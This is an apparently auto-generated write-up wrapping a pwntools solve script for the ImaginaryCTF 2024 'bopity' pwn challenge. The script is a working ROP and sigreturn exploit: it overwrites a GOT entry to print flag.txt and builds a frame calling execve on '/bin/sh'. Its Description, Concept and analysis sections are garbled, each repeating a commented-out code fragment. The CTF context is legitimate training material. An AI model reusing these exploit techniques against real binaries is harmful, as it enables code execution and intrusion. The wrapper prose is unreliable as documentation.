# challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5DABF0DAF7C388D5`
> Repository: ImaginaryCTF/ImaginaryCTF-2024-Challenges
> Original path: Pwn/bopity/challenge/solve.py
> Source: https://github.com/ImaginaryCTF/ImaginaryCTF-2024-Challenges/blob/21ea0e040638b953f5cc0efca1d900024899a7bc/Pwn/bopity/challenge/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** ImaginaryCTF 2024 Challenges
**Difficulty:** 

## Description

gdb.attach(conn) conn = remote("localhost", 1337)

## Concept

gdb.attach(conn) conn = remote("localhost", 1337)

## Objective

Use the documented challenge script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- challenge
- binary_exploitation

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

gdb.attach(conn) conn = remote("localhost", 1337)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
from pwn import *

context.binary = elf = ELF("./vuln")
conn = elf.process()
#gdb.attach(conn)
#conn = remote("localhost", 1337)
rop = ROP(elf)

payload = b"a"*8
payload += p64(0x404018 + 0x8) # fgets got
payload += p64(0x401142)
conn.sendline(payload)

frame = SigreturnFrame()
frame.rax = 59
frame.rip = 0x401198
frame.rdi = 0x404048 + 160
frame.rsi = 0
frame.rdx = 0
frame.rsp = u64(b"/bin/sh\0")

payload = b""
payload += p64(elf.sym.printfile) # goes into fgets got
payload += p64(0x404038) # flag.txt
payload += p64(0x401142)
payload += b"flag.txt"
payload += p64(0)
payload += p64(0x401198) # syscall
payload += bytes(frame)
conn.sendline(payload)

conn.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ImaginaryCTF/ImaginaryCTF-2024-Challenges`
- Path: `Pwn/bopity/challenge/solve.py`
- Commit: `21ea0e040638b953f5cc0efca1d900024899a7bc`
- URL: https://github.com/ImaginaryCTF/ImaginaryCTF-2024-Challenges/blob/21ea0e040638b953f5cc0efca1d900024899a7bc/Pwn/bopity/challenge/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
